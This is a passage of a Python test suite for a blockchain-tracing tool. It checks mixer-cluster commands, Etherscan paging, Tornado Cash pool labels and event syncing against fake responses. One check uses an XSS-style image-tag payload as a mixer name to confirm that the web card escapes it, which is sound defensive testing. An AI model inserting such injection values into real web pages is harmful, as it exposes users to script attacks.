          fa158["bc1qmember158"]["cluster"]["seeded_from"] == {"entity": "cr:blender", "name": "Blender.io"}
          and fa158["bc1qmember158"]["type"] == "unknown" and fa158["bc1qnobody158"]["cluster"] is None)
finally:
    (trace158._outflows, trace158.offramp.detect, trace158.deadend.of, trace158.coinjoin_steps,
     trace158.history_cut, trace158.labels.enrich, trace158.prices.native_price, chains.OFFLINE) = saved158
    bulk156.DB_PATH, bulk156.HIDDEN_PATH = real156
    bulk156._reset()
    labels._KNOWN.clear()
    store.clear()

section("159. mixers list, show and grow; cluster and store clusters name a mixer's cluster (add-custodial-mixers 3.2)")
bulk156.DB_PATH, bulk156.HIDDEN_PATH = dir156 / "bulk159.sqlite", dir156 / "hidden159.json"
bulk156._reset()
saved159 = (bitcoin.co_inputs, chains.OFFLINE)
bitcoin.co_inputs = co156
chains.OFFLINE = False
try:
    store.clear()
    labels._KNOWN.clear()
    labels._load()
    ofac156([(seed156(1), BLH156), (seed156(2), BLH156)])
    G156.clear()
    G156[seed156(1)] = [{"txid": "t1", "inputs": ["bc1qm159"], "wide": False, "coinjoin": None}]
    run159 = CliRunner()
    r159 = run159.invoke(cli110.app, ["mixers", "list"], env={"COLUMNS": "200"})
    check("mixers list: the four mixers, how they ended, seed counts, no stored cluster yet",
          r159.exit_code == 0 and "Blender.io" in r159.output and "2022-05-06 (sanctioned)" in r159.output
          and "2 from lists, 0 from documents" in r159.output and "Bitcoin Fog" in r159.output
          and "no stored cluster" in r159.output, r159.output)
    r159 = run159.invoke(cli110.app, ["mixers", "show", "helix"], env={"COLUMNS": "200"})
    check("an unknown mixer exits with the catalogue names",
          r159.exit_code == 1 and "Blender.io, Sinbad, ChipMixer, Bitcoin Fog" in r159.output, r159.output)
    r159 = run159.invoke(cli110.app, ["mixers", "show", "chipmixer"], env={"COLUMNS": "200"})
    check("ChipMixer: its sources, the documents checked, no published addresses found",
          r159.exit_code == 0 and "2:23-mj-00528" in r159.output
          and "no published addresses found in the documents checked above" in r159.output, r159.output)
    READS156.clear()
    r159 = run159.invoke(cli110.app, ["mixers", "grow", "blender"], env={"COLUMNS": "200"})
    check("mixers grow: Blender.io mixer cluster, heuristic, seeds and the co-signer, the lead caveat",
          r159.exit_code == 0 and "Blender.io mixer cluster — heuristic: common-input" in r159.output
          and "grown from 2 published addresses (os-us_ofac_sdn)" in r159.output and "bc1qm159" in r159.output
          and "heuristic: mixer-cluster" in r159.output and len(READS156) == 3, r159.output)
    r159 = run159.invoke(cli110.app, ["mixers", "grow", "blender", "--max-reads", "501"])
    check("a cap above the maximum is refused", r159.exit_code == 1 and "500" in r159.output, r159.output)
    r159 = run159.invoke(cli110.app, ["mixers", "show", "blender", "--json"])
    j159 = json.loads(r159.output)
    check("mixers show --json: mixer, seeds, notes and the cluster with seeded_from and seeds",
          j159["mixer"]["id"] == "cr:blender" and len(j159["seeds"]) == 2
          and j159["clusters"]["btc"]["seeded_from"]["name"] == "Blender.io"
          and len(j159["clusters"]["btc"]["seeds"]) == 2 and j159["clusters"]["btc"]["size"] == 3, r159.output[:300])
    chains.OFFLINE = True
    READS156.clear()
    r159 = run159.invoke(cli110.app, ["--offline", "mixers", "grow", "blender"], env={"COLUMNS": "200"})
    check("offline grow: the stored cluster, said offline, nothing read",
          r159.exit_code == 0 and READS156 == [] and "offline" in r159.output and "bc1qm159" in r159.output, r159.output)
    chains.OFFLINE = False
    r159 = run159.invoke(cli110.app, ["store", "clusters"], env={"COLUMNS": "200"})
    check("store clusters names the mixer's cluster", "Blender.io mixer" in r159.output, r159.output)
    r159 = run159.invoke(cli110.app, ["cluster", "bc1qm159"], env={"COLUMNS": "200"})
    check("cluster on a member of a mixer's cluster: an error naming the mixer and mixers show",
          r159.exit_code == 1 and "Blender.io (mixer; heuristic cluster)" in r159.output and "mixers show" in r159.output,
          r159.output)
finally:
    bitcoin.co_inputs, chains.OFFLINE = saved159
    bulk156.DB_PATH, bulk156.HIDDEN_PATH = real156
    bulk156._reset()
    labels._KNOWN.clear()
    store.clear()

section("160. Web: a mixer's cluster in /api/cluster and graph facts, never grown from the page; the card and lead escape (add-custodial-mixers 3.3)")
bulk156.DB_PATH, bulk156.HIDDEN_PATH = dir156 / "bulk160.sqlite", dir156 / "hidden160.json"
bulk156._reset()
saved160 = (bitcoin.co_inputs, chains.OFFLINE)
bitcoin.co_inputs = co156
chains.OFFLINE = False
SEED160, MEM160 = "bc1qw508d6qejxtdg4y5r3zarvary0c5xw7kv8f3t4", "bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq"
try:
    store.clear()
    labels._KNOWN.clear()
    labels._load()
    ofac156([(SEED160, BLH156)])
    G156.clear()
    G156[SEED160] = [{"txid": "t1", "inputs": [MEM160], "wide": False, "coinjoin": None}]
    mixers156.grow(BL156, max_reads=1)
    client160 = webapp158.create_app().test_client()
    READS156.clear()
    c160 = client160.get(f"/api/cluster?chain=btc&address={MEM160}&grow=1").get_json()["cluster"]
    check("/api/cluster on a member: the stored mixer cluster with seeded_from, grow=1 reads nothing, no growth offered",
          c160["seeded_from"]["name"] == "Blender.io" and READS156 == [] and c160["can_grow"] is False
          and c160["size"] == 2 and c160["seeds"][0]["address"] == SEED160, str({k: c160.get(k) for k in ("seeded_from", "can_grow")}))
    s160 = client160.get(f"/api/cluster?chain=btc&address={SEED160}&grow=1").get_json()["cluster"]
    check("/api/cluster on a seed: the same, nothing read", s160["seeded_from"]["entity"] == "cr:blender" and READS156 == [])
    f160 = client160.get(f"/api/graph-facts?chain=btc&addresses={MEM160}").get_json()["facts"][MEM160]
    check("/api/graph-facts carries seeded_from", f160["cluster"]["seeded_from"] == {"entity": "cr:blender", "name": "Blender.io"})
finally:
    bitcoin.co_inputs, chains.OFFLINE = saved160
    bulk156.DB_PATH, bulk156.HIDDEN_PATH = real156
    bulk156._reset()
    labels._KNOWN.clear()
    store.clear()
html160 = (pathlib137.Path(webapp158.__file__).parent / "web" / "index.html").read_text(encoding="utf-8")
defs160 = "\n".join(js_decl100(n) for n in ("esc", "short", "fmtTs", "card", "kv", "clusterHtml", "leadsHtml", "clusterText"))
if node100 and "function leadsHtml(" in defs160:
    k160 = {"size": 2, "read": 1, "confidence": "high", "confidence_reason": "x", "complete": False, "stop_reason": "s",
            "labelled": 0, "unread": 1, "can_grow": False, "offline": False, "merged_from": [], "as_of": 1750000000,
            "description": "addresses that co-sign inputs", "id": 7, "method": "common-input",
            "seeded_from": {"entity": "cr:x", "name": EVIL142, "source": "os-us_ofac_sdn"},
            "seeds": [{"address": "a"}, {"address": "b", "gone": True}]}
    script160 = (defs160 + "\nprocess.stdout.write(JSON.stringify([clusterHtml({cluster:" + json100.dumps(k160) + "}),"
                 " leadsHtml([{text:" + json100.dumps("probably a " + EVIL142 + " wallet") + "}]), leadsHtml(null),"
                 " clusterText(" + json100.dumps(dict(k160, seeded_from={"name": "Blender.io"})) + ")]));")
    out160 = sp100.run([node100, "-"], input=script160, capture_output=True, text=True, timeout=30)
    card160, lead160, none160, text160 = json100.loads(out160.stdout) if out160.returncode == 0 else ["", "", "x", ""]
    check("the mixer cluster card names the mixer escaped, counts current seeds, offers no Grow button",
          card160 and "<img" not in card160 and "&lt;img src=x onerror=alert(1)&gt; mixer cluster" in card160
          and "1 published addresses (os-us_ofac_sdn)" in card160 and "clusterGo" not in card160
          and "chainrecon mixers grow" in card160, out160.stderr[:300] or card160[:300])
    check("the Overview lead line escapes and says it is a lead; no leads, nothing",
          "<img" not in lead160 and "&lt;img" in lead160 and "a lead, not a label" in lead160 and none160 == "")
    check("graph tooltips name the mixer's cluster", text160.startswith("Blender.io mixer cluster (heuristic) · 2 addresses"),
          text160)
else:
    check("the mixer card and lead line escape (node not found: source check only)",
          "esc(mx.name)" in defs160 and "esc(h.text" in defs160)
check("the Overview shows leads under the risk categories", "leadsHtml(p.heuristics)+" in html160)

section("161. Etherscan pages hold 1,000 rows: a larger --limit pages on to it (fix-etherscan-page-size 1.1)")
from chainrecon.fetchers import etherscan as es161
check("Etherscan's page is 1,000 rows", es161.MAX_OFFSET == 1000, str(es161.MAX_OFFSET))
check("no account-list request or stub fetcher in sections 1-160 asked for more than 1,000 rows",
      OVERSIZED == [], str(OVERSIZED[:5]))
SENDS161 = [raw73(i, SEED73, PAYEES73[i % 40], WEI73, 10_000 - i) for i in range(2500)]   # all count
REQ161 = []


def etherscan161(history, name):
    """A list that answers as Etherscan does: at most 1,000 rows a call, endblock inclusive."""
    def get(address, chain="eth", limit=1000, sort="desc", *, startblock=None, endblock=None):
        REQ161.append((name, limit, endblock))
        if int(limit) > 1000:
            raise AssertionError(f"{name} asked for {limit} rows")
        rows = [t for t in history if endblock is None or int(t["blockNumber"]) <= endblock]
        rows.sort(key=lambda t: int(t["blockNumber"]), reverse=True)
        return rows[:min(int(limit), 1000)]
    return get


saved161 = (es161.get_txs, es161.get_internal_txs, chains.USE_STORE, chains.HISTORY_PAGES,
            prices73.native_price, dict(chains._READS))
try:
    chains.USE_STORE, chains.HISTORY_PAGES = False, 5
    prices73.native_price = lambda chain="eth": None
    es161.get_txs, es161.get_internal_txs = etherscan161(SENDS161, "txlist"), etherscan161([], "internal")
    rows161, hist161 = chains._evm_native(SEED73, "eth", 2500)
    tx161 = [r for r in REQ161 if r[0] == "txlist"]
    check("--limit 2500 newest first: 3 txlist requests of 1,000, each below the last page's lowest block",
          [(l, e) for _, l, e in tx161] == [(1000, None), (1000, 9001), (1000, 8002)], str(tx161))
    check("--limit 2500: all 2,500 rows once, the history complete and not cut",
          hist161.rows == 2500 and len({r["hash"] for r in rows161}) == 2500 and hist161.complete
          and not hist161.cut and hist161.pages == 3, str(hist161))
    del REQ161[:]
    rows161b, hist161b = chains._evm_native(SEED73, "eth", 1000)
    check("the default --limit 1000 still makes one request and stops there",
          len([r for r in REQ161 if r[0] == "txlist"]) == 1 and hist161b.rows == 1000 and not hist161b.cut,
          str(REQ161))
    del REQ161[:]
    chains.HISTORY_PAGES = 2
    chains._READS.clear()
    rows161c = chains.transfers(SEED73, "eth", 2500)
    cut161 = trace73.history_cut(SEED73, "eth")
    check("--history-pages 2: two requests, 1,999 rows (the boundary block once), the read is cut",
          len([r for r in REQ161 if r[0] == "txlist"]) == 2 and len(rows161c) == 1999, str(REQ161))
    check("the trace says the history was cut: 2 pages, 1,999 rows, a note",
          cut161 is not None and cut161["pages"] == 2 and cut161["rows"] == 1999 and cut161["note"], str(cut161))
finally:
    (es161.get_txs, es161.get_internal_txs, chains.USE_STORE, chains.HISTORY_PAGES,
     prices73.native_price, reads161) = saved161
    chains._READS.clear()
    chains._READS.update(reads161)

section("162. Oldest first pages forward over whole blocks to --limit (fix-etherscan-page-size 1.2)")
FUNDER162 = "0x" + "f1" * 20
# 2,600 entries, three to a block (blocks 100-966): page edges fall inside a block
ASC162 = [raw73(i, FUNDER162 if i == 0 else SPAM73, SEED73, WEI73, 100 + i // 3) for i in range(2600)]
REQ162 = []


def forward162(history, name):
    """Etherscan's sort=asc: at most 1,000 rows from startblock (inclusive), oldest first."""
    def get(address, chain="eth", limit=1000, sort="desc", *, startblock=None, endblock=None):
        REQ162.append((name, limit, sort, startblock))
        if int(limit) > 1000:
            raise AssertionError(f"{name} asked for {limit} rows")
        rows = [t for t in history if startblock is None or int(t["blockNumber"]) >= startblock]
        rows.sort(key=lambda t: int(t["blockNumber"]), reverse=(sort != "asc"))
        return rows[:min(int(limit), 1000)]
    return get


saved162 = (es161.get_txs, es161.get_internal_txs, chains.USE_STORE, chains.HISTORY_PAGES, prices73.native_price)
try:
    chains.USE_STORE, chains.HISTORY_PAGES = False, 5
    prices73.native_price = lambda chain="eth": None
    es161.get_txs, es161.get_internal_txs = forward162(ASC162, "txlist"), forward162([], "internal")
    rows162, hist162 = chains._evm_native(SEED73, "eth", 2500, oldest=True)
    tx162 = [r for r in REQ162 if r[0] == "txlist"]
    check("the first 2,500 oldest first in 3 asc pages, each from the last page's highest block",
          [(l, srt, b) for _, l, srt, b in tx162] == [(1000, "asc", None), (1000, "asc", 433), (1000, "asc", 766)],
          str(tx162))
    check("exactly the first 2,500 entries: none twice, none lost at a block edge, not cut",
          [r["hash"] for r in rows162] == [t["hash"] for t in ASC162[:2500]] and not hist162.cut
          and hist162.pages == 3, f"{len(rows162)} {hist162}")
    del REQ162[:]
    chains.HISTORY_PAGES = 2
    rows162b, hist162b = chains._evm_native(SEED73, "eth", 2500, oldest=True)
    check("at the page cap (2) the read stops, keeps its first rows in order, and is cut",
          len([r for r in REQ162 if r[0] == "txlist"]) == 2 and hist162b.cut
          and [r["hash"] for r in rows162b] == [t["hash"] for t in ASC162[:len(rows162b)]], str(hist162b))
    chains.HISTORY_PAGES = 5
    del REQ162[:]
    ONE162 = [raw73(i, SPAM73, SEED73, WEI73, 500) for i in range(1000)] + [raw73(5000, SPAM73, SEED73, WEI73, 501)]
    es161.get_txs = forward162(ONE162, "txlist")
    rows162c, hist162c = chains._evm_native(SEED73, "eth", 2500, oldest=True)
    check("a full page all in one block cannot be paged: one request, 1,000 rows, cut",
          len([r for r in REQ162 if r[0] == "txlist"]) == 1 and len(rows162c) == 1000 and hist162c.cut,
          f"{REQ162} {hist162c}")
    del REQ162[:]
    es161.get_txs = forward162(ASC162, "txlist")
    f162 = funder23.first_funder(SEED73, "eth")
    check("funder (limit 200) still makes one request per list, and finds the first sender",
          [(n, l) for n, l, _, _ in REQ162] == [("txlist", 200), ("internal", 200)]
          and f162 and f162.get("funder", f162.get("address")) == FUNDER162, f"{REQ162} {f162}")
finally:
    (es161.get_txs, es161.get_internal_txs, chains.USE_STORE, chains.HISTORY_PAGES, prices73.native_price) = saved162

section("163. A page a few rows short is read on from: Etherscan leaves rows out (fix-etherscan-page-size 1.3)")
check("maybe_full: 998 and 900 of 1,000 may go on, 899 and 300 end; 1 of 1 is full",
      es161.maybe_full(998, 1000) and es161.maybe_full(900, 1000) and not es161.maybe_full(899, 1000)
      and not es161.maybe_full(300, 1000) and es161.maybe_full(1, 1) and not es161.maybe_full(0, 1))
REQ163 = []


def leaky163(history, name, sort_default="desc"):
    """Etherscan as seen live: a page with more after it comes back 2 rows short (its
    last two, which are in the next page again: the cursor block is inclusive)."""
    def get(address, chain="eth", limit=1000, sort="desc", *, startblock=None, endblock=None):
        REQ163.append((name, sort, startblock, endblock))
        rows = [t for t in history if (endblock is None or int(t["blockNumber"]) <= endblock)
                and (startblock is None or int(t["blockNumber"]) >= startblock)]
        rows.sort(key=lambda t: int(t["blockNumber"]), reverse=(sort != "asc"))
        page = rows[:min(int(limit), 1000)]
        return page[:-2] if len(rows) > len(page) else page
    return get


def n163(name):
    return len([r for r in REQ163 if r[0] == name])


DESC163 = [raw73(i, SEED73, PAYEES73[i % 40], WEI73, 10_000 - i) for i in range(2500)]
ASC163 = [raw73(i, SEED73, PAYEES73[i % 40], WEI73, 100 + i) for i in range(2500)]
saved163 = (es161.get_txs, es161.get_internal_txs, chains.USE_STORE, chains.HISTORY_PAGES, prices73.native_price)
try:
    chains.USE_STORE, chains.HISTORY_PAGES = False, 5
    prices73.native_price = lambda chain="eth": None
    es161.get_internal_txs = leaky163([], "internal")
    es161.get_txs = leaky163(DESC163, "txlist")
    rows163, hist163 = chains._evm_native(SEED73, "eth", 2500)
    check("998-row pages newest first: read on, all 2,500 rows once, complete",
          len({r["hash"] for r in rows163}) == 2500 and hist163.rows == 2500 and hist163.complete
          and not hist163.cut and n163("txlist") == 3, f"{n163('txlist')} {hist163}")
    del REQ163[:]
    rows163b, hist163b = chains._evm_native(SEED73, "eth", 2500, oldest=True)
    check("998-row pages oldest first: exactly the first 2,500, in order",
          [r["hash"] for r in rows163b] == [t["hash"] for t in DESC163[::-1][:2500]], f"{len(rows163b)} {REQ163[:4]}")
    del REQ163[:]
    es161.get_txs = leaky163(DESC163[:950], "txlist")
    rows163c, hist163c = chains._evm_native(SEED73, "eth", 1000)
    check("a 950-row history: a second request confirms the end, complete with 950 rows",
          n163("txlist") == 2 and hist163c.rows == 950 and hist163c.complete and not hist163c.cut,
          f"{REQ163} {hist163c}")
    del REQ163[:]
    es161.get_txs = leaky163(DESC163[:300], "txlist")
    rows163d, hist163d = chains._evm_native(SEED73, "eth", 1000)
    check("a 300-row history still costs one request per list", n163("txlist") == 1 and n163("internal") == 1
          and hist163d.complete, str(REQ163))
    del REQ163[:]
    es161.get_txs = leaky163(DESC163, "txlist")
    chains.HISTORY_PAGES = 1
    rows163e, hist163e = chains._evm_native(SEED73, "eth", 2500)
    check("a nearly full page at the page cap is cut, not complete", hist163e.cut and not hist163e.complete,
          str(hist163e))
finally:
    (es161.get_txs, es161.get_internal_txs, chains.USE_STORE, chains.HISTORY_PAGES, prices73.native_price) = saved163


def leaky_call163(history):
    def call(params):
        lo, hi = int(params["startblock"]), int(params["endblock"])
        rows = sorted((t for t in history if lo <= int(t["blockNumber"]) <= hi),
                      key=lambda t: int(t["blockNumber"]), reverse=True)
        page = rows[:int(params["offset"])]
        return {"status": "1", "result": page[:-2] if len(rows) > len(page) else page}
    return call


frozen163, cut163 = rr104.eth_list(leaky_call163(DESC163[:1500]), "txlist", SEED73, 0, 99_999_999)
check("the freezer reads on past a 998-row page: all 1,500 rows once, not cut",
      len(frozen163) == 1500 and len({t["hash"] for t in frozen163}) == 1500 and not cut163,
      f"{len(frozen163)} {cut163}")
section("164. Tornado Cash pool catalogue: four ETH pools, all labelled mixer, the 1 ETH pool included (add-tornado-linking 1.2)")
from chainrecon import tornado as tornado161
known161 = json.loads((pathlib152.Path(labels.__file__).parent / "known.json").read_text(encoding="utf-8"))
check("four ETH pools on Ethereum, 0.1 / 1 / 10 / 100 ETH, lower-case, with a first block",
      [(p["name"], p["denomination"]) for p in tornado161.POOLS]
      == [("0.1 ETH", 10 ** 17), ("1 ETH", 10 ** 18), ("10 ETH", 10 ** 19), ("100 ETH", 10 ** 20)]
      and all(p["chain"] == "eth" and p["address"] == p["address"].lower() and p["first_block"] > 9_000_000
              for p in tornado161.POOLS))
check("every pool and router has a known.json label of type mixer, entity tornado",
      all(known161.get(a, {}).get("type") == "mixer" and known161[a].get("entity") == "tornado"
          for a in [p["address"] for p in tornado161.POOLS] + [r["address"] for r in tornado161.ROUTERS]),
      str([a for a in [p["address"] for p in tornado161.POOLS] if a not in known161]))
k161 = known161["0x47ce0c6ed5b0ce3d3a51fdb1c52dc66a7c3c2936"]
check("the 1 ETH pool is labelled as such with its own-check source",
      k161["name"] == "Tornado Cash: 1 ETH" and k161["source_kind"] == "research" and "denomination()" in k161["source"])
check("pool() finds a pool in any case and nothing else; is_router() knows the routers",
      tornado161.pool("0x47CE0C6ED5B0CE3D3A51FDB1C52DC66A7C3C2936")["name"] == "1 ETH"
      and tornado161.pool("0x47ce0c6ed5b0ce3d3a51fdb1c52dc66a7c3c2936", "bsc") is None
      and tornado161.pool("0x" + "00" * 20) is None
      and tornado161.is_router("0xD90E2F925DA726B50C4ED8D0FB90AD053324F31B")
      and not tornado161.is_router(tornado161.POOLS[0]["address"]))

section("165. Etherscan getLogs over whole blocks: pages split at a block, a full block read alone, not cached, key redacted (add-tornado-linking 1.3)")
from chainrecon.fetchers import etherscan as es162, http as http162
from chainrecon import config as config162
# 2,600 invented logs: blocks 100..? with 3 rows each, then block 5000 with 1,200 rows, then 5 more blocks
LOGS162 = []
for b in range(100, 100 + 400):
    for i in range(3):
        LOGS162.append({"blockNumber": hex(b), "logIndex": hex(i), "transactionHash": f"0x{b:060x}{i:04x}"})
for i in range(1200):
    LOGS162.append({"blockNumber": hex(5000), "logIndex": hex(i), "transactionHash": f"0x{5000:060x}{i:04x}"})
for b in range(6000, 6005):
    LOGS162.append({"blockNumber": hex(b), "logIndex": "0x0", "transactionHash": f"0x{b:060x}0000"})
calls162 = []
def fake162(chain, params, cache_age=3600, _tries=0, cache=True):
    calls162.append(dict(params, _cache=cache))
    lo, hi = int(params["fromBlock"]), (10 ** 9 if params["toBlock"] == "latest" else int(params["toBlock"]))
    rows = [r for r in LOGS162 if lo <= int(r["blockNumber"], 16) <= hi]
    page, off = int(params["page"]), int(params["offset"])
    return {"status": "1", "result": rows[(page - 1) * off: page * off]}
real_call162, real_wait162 = es162._call, es162.EMPTY_RETRY_WAIT
es162._call = fake162
es162.EMPTY_RETRY_WAIT = 0
try:
    got162, cursors162, pages162 = [], [], []
    for rows, nxt in es162.log_pages("0x" + "ab" * 20, from_block=0):
        got162.extend(rows); cursors162.append(nxt); pages162.append(rows)
    keys162 = [(r["blockNumber"], r["logIndex"]) for r in got162]
    check("every log read exactly once, in order", keys162 == [(r["blockNumber"], r["logIndex"]) for r in LOGS162]
          and len(set(keys162)) == len(keys162), f"{len(keys162)} of {len(LOGS162)}")
    check("no page ends inside a block: each cursor is the first block not yet read",
          all(all(int(r["blockNumber"], 16) < n for r in pages162[i])
              and all(int(r["blockNumber"], 16) >= n for r in pages162[i + 1])
              for i, n in enumerate(cursors162[:-1]))
          and cursors162[-1] is None and 5001 in cursors162, str(cursors162))
    check("a block with 1,200 logs is read alone in two pages",
          [(c["fromBlock"], c["toBlock"], c["page"]) for c in calls162 if c["fromBlock"] == c["toBlock"] == "5000"]
          == [("5000", "5000", "1"), ("5000", "5000", "2")], str(calls162[-4:]))
    check("pages are not cached by default", all(c["_cache"] is False for c in calls162)
          and all(c["module"] == "logs" and c["action"] == "getLogs" and c["offset"] == "1000" for c in calls162))
    calls162.clear()
    list(es162.log_pages("0x" + "ab" * 20, from_block=0, topic0="0xfeed"))
    check("topic0 is passed when given", all(c.get("topic0") == "0xfeed" for c in calls162))
    # Etherscan once answered an empty page mid-range (2026-11-27): it is asked again
    flaky162 = {"left": 1}
    def flaky_call162(chain, params, cache_age=3600, _tries=0, cache=True):
        if int(params["fromBlock"]) == 5000 and params["page"] == "1" and flaky162["left"]:
            flaky162["left"] -= 1
            calls162.append(dict(params, _cache=cache))
            return {"status": "0", "message": "No records found", "result": []}
        return fake162(chain, params, cache_age, _tries, cache)
    es162._call = flaky_call162
    calls162.clear()
    again162 = [r for rows, _ in es162.log_pages("0x" + "ab" * 20, from_block=0) for r in rows]
    check("an empty page mid-range is asked again, and nothing is lost",
          len(again162) == len(LOGS162) and flaky162["left"] == 0
          and sum(1 for c in calls162 if c["fromBlock"] == "5000" and c["page"] == "1") >= 2, str(len(again162)))
finally:
    es162._call, es162.EMPTY_RETRY_WAIT = real_call162, real_wait162
real_key162, real_get162 = config162.ETHERSCAN_API_KEY, es162.requests.get
config162.ETHERSCAN_API_KEY = "SECRETKEY162"
def boom162(url, params=None, timeout=None):
    raise es162.requests.ConnectionError(f"failed for {url}?apikey={params['apikey']}&module=logs")
es162.requests.get = boom162
try:
    try:
        es162.get_logs("0x" + "ab" * 20, from_block=1)
        err162 = ""
    except es162.EtherscanError as e:
        err162 = str(e)
    check("an error names the failure without the key", err162 and "SECRETKEY162" not in err162, err162)
finally:
    config162.ETHERSCAN_API_KEY, es162.requests.get = real_key162, real_get162

section("166. tornado sync: events and senders stored per page, resumed, capped, an error keeps earlier pages, offline refused (add-tornado-linking 1.4)")
import sqlite3 as sqlite163
from chainrecon import tornado as tn163, store as store163, chains as chains163
from chainrecon.fetchers import etherscan as es163
P163 = tn163.POOLS[1]["address"]                 # the 1 ETH pool
DAI163 = "0x" + "da" * 20                        # a pool not in the catalogue
ROUTER163 = tn163.ROUTERS[-1]["address"]          # the router (patched below to start early)
def word163(a):
    return "0" * 24 + a[2:]
def dep163(b, i, note):
    return {"address": P163, "topics": [tn163.DEPOSIT_TOPIC, "0x" + note * 64], "data": "0x" + "0" * 128,
            "blockNumber": hex(b), "timeStamp": hex(1_600_000_000 + b), "gasPrice": hex(20 * 10 ** 9),
            "logIndex": hex(i), "transactionHash": f"0x{b:062x}{i:02x}"}
def wd163(b, i, to, relayer, fee):
    return {"address": P163, "topics": [tn163.WITHDRAWAL_TOPIC, "0x" + word163(relayer)],
            "data": "0x" + word163(to) + "ab" * 32 + f"{fee:064x}",
            "blockNumber": hex(b), "timeStamp": hex(1_600_000_000 + b), "gasPrice": hex(31 * 10 ** 9),
            "logIndex": hex(i), "transactionHash": f"0x{b:062x}{i:02x}"}
ALICE163, BOB163, REL163 = "0x" + "a1" * 20, "0x" + "b0" * 20, "0x" + "ee" * 20
ZERO163 = "0x" + "00" * 20
LOGS163 = [dep163(9_200_000, 0, "1"), dep163(9_200_001, 0, "2"), dep163(9_200_002, 0, "3"),
           wd163(9_200_010, 0, BOB163, ZERO163, 0), wd163(9_200_011, 0, BOB163.upper().replace("0X", "0x"), REL163, 5 * 10 ** 15)]
def note163(b, i, sender):
    return {"address": ROUTER163, "topics": [tn163.NOTE_TOPIC, "0x" + word163(sender)], "data": "0x",
            "blockNumber": hex(b), "timeStamp": hex(1_600_000_000 + b), "gasPrice": "0x1",
            "logIndex": hex(i + 5), "transactionHash": f"0x{b:062x}{i:02x}"}
LOGS163 += [note163(9_200_000, 0, ALICE163),                       # deposit 1 through the router
            note163(9_200_005, 0, ALICE163),                       # a note of another pool's deposit: not stored
            {"address": ROUTER163, "topics": ["0x02826f62" + "0" * 56, "0x" + word163(ALICE163)], "data": "0x",
             "blockNumber": hex(9_200_006), "timeStamp": "0x1", "gasPrice": "0x1", "logIndex": "0x0",
             "transactionHash": f"0x{9_200_006:062x}00"}]          # another event of the router: ignored
TXS163 = {P163: [{"hash": f"0x{9_200_001:062x}00", "from": ALICE163, "to": P163, "blockNumber": "9200001",
                  "isError": "0", "input": "0xb214faa5"},          # deposit 2 called the pool directly
                 {"hash": f"0x{9_200_011:062x}00", "from": BOB163, "to": P163, "blockNumber": "9200011",
                  "isError": "0", "input": "0x21a0adb6"}]}         # a direct withdrawal: not a deposit, not stored
# deposit 3 (block 9,200,002) came through a contract ChainRecon does not read: its sender stays unknown
HEAD163 = [9_200_100]
calls163, fail163 = [], {"at": None}
def fake163(chain, params, cache_age=3600, _tries=0, cache=True):
    calls163.append(dict(params, _cache=cache))
    if fail163["at"] is not None and len(calls163) == fail163["at"]:
        raise es163.EtherscanError("Etherscan answered: Max rate limit reached")
    if params.get("action") == "eth_blockNumber":
        return {"result": hex(HEAD163[0])}
    if params.get("action") == "getLogs":
        lo, hi = int(params["fromBlock"]), int(params["toBlock"])
        rows = [r for r in LOGS163 if r["address"] == params["address"] and lo <= int(r["blockNumber"], 16) <= hi
                and (not params.get("topic0") or r["topics"][0] == params["topic0"])]
        pg, off = int(params["page"]), int(params["offset"])
        return {"status": "1", "result": rows[(pg - 1) * off: pg * off]}
    if params.get("action") == "txlist":
        lo, hi = int(params["startblock"]), int(params["endblock"])
        rows = [t for t in TXS163.get(params["address"], []) if lo <= int(t["blockNumber"]) <= hi]
        return {"status": "1", "result": rows[:int(params["offset"])]}
    raise AssertionError(params)
def wipe163():
    c = sqlite163.connect(store163.DB_PATH)
    c.executescript("DELETE FROM tornado_events; DELETE FROM tornado_senders; DELETE FROM tornado_sync;")
    c.commit(); c.close()
real163 = (es163._call, es163.LOGS_PAGE, tn163.TXLIST_PAGE, tn163.ROUTERS, es163.EMPTY_RETRY_WAIT)
es163._call = fake163
es163.EMPTY_RETRY_WAIT = 0
# one router, starting before the invented blocks (the real ones start at 11.4M and later)
tn163.ROUTERS = [dict(tn163.ROUTERS[-1], first_block=9_100_000)]
try:
    store163.tornado_status()                        # creates the tables in the test home
    wipe163()
    rep163 = tn163.sync(max_requests=100)
    st163 = store163.tornado_status()
    p163 = st163["pools"].get(P163, {})
    check("a sync stores the pool's deposits and withdrawals up to head − 12, and says so",
          rep163["stopped"] == "done" and rep163["to_block"] == 9_200_088 and p163.get("deposits") == 3
          and p163.get("withdrawals") == 2 and tn163.stop_text(rep163).startswith("synced to block 9,200,088"),
          str((rep163, p163)))
    check("depositors: from the router's EncryptedNote and from direct pool calls, only for stored deposits; "
          "one deposit without a sender counted",
          st163["senders"] == 2 and p163.get("no_sender") == 1, str(st163))
    c163 = sqlite163.connect(store163.DB_PATH)
    w163 = c163.execute("SELECT recipient, relayer, fee, gas_price FROM tornado_events WHERE kind='withdrawal' "
                        "ORDER BY block").fetchall()
    s163 = dict(c163.execute("SELECT tx, sender FROM tornado_senders").fetchall())
    c163.close()
    check("a withdrawal keeps its recipient (lower case), relayer ('' when none), fee in wei and gas price",
          w163 == [(BOB163, "", "0", str(31 * 10 ** 9)),
                   (BOB163, REL163, str(5 * 10 ** 15), str(31 * 10 ** 9))], str(w163))
    check("deposit 1's sender from the router's note, deposit 2's from the pool's txlist; no other tx stored",
          s163 == {f"0x{9_200_000:062x}00": ALICE163, f"0x{9_200_001:062x}00": ALICE163}, str(s163))
    zero163 = tn163.parse_log(dict(dep163(9_200_000, 0, "1"), logIndex="0x", transactionIndex="0x"), P163)
    check("Etherscan's '0x' for zero (logIndex 0) reads as 0", zero163 and zero163["log_index"] == 0
          and tn163._int("0x") == 0 and tn163._int("0x1f") == 31 and tn163._int("31") == 31, str(zero163))
    check("event pages and txlists bypass the HTTP cache", all(c["_cache"] is False for c in calls163))
    calls163.clear()
    rep163b = tn163.sync(max_requests=100)
    check("a second sync with nothing new asks only for the head", rep163b["requests"] == 1
          and [c["action"] for c in calls163] == ["eth_blockNumber"], str(calls163))
    LOGS163.append(dep163(9_200_095, 0, "4")); HEAD163[0] = 9_200_200
    calls163.clear()
    tn163.sync(max_requests=100)
    gl163 = [c for c in calls163 if c["action"] == "getLogs"]
    check("a later sync reads only blocks after the last stored one",
          gl163 and all(int(c["fromBlock"]) == 9_200_089 for c in gl163)
          and store163.tornado_status()["pools"][P163]["deposits"] == 4, str(gl163))
    # small pages: the cap and an error stop between whole pages
    es163.LOGS_PAGE, tn163.TXLIST_PAGE = 2, 2
    wipe163(); calls163.clear()
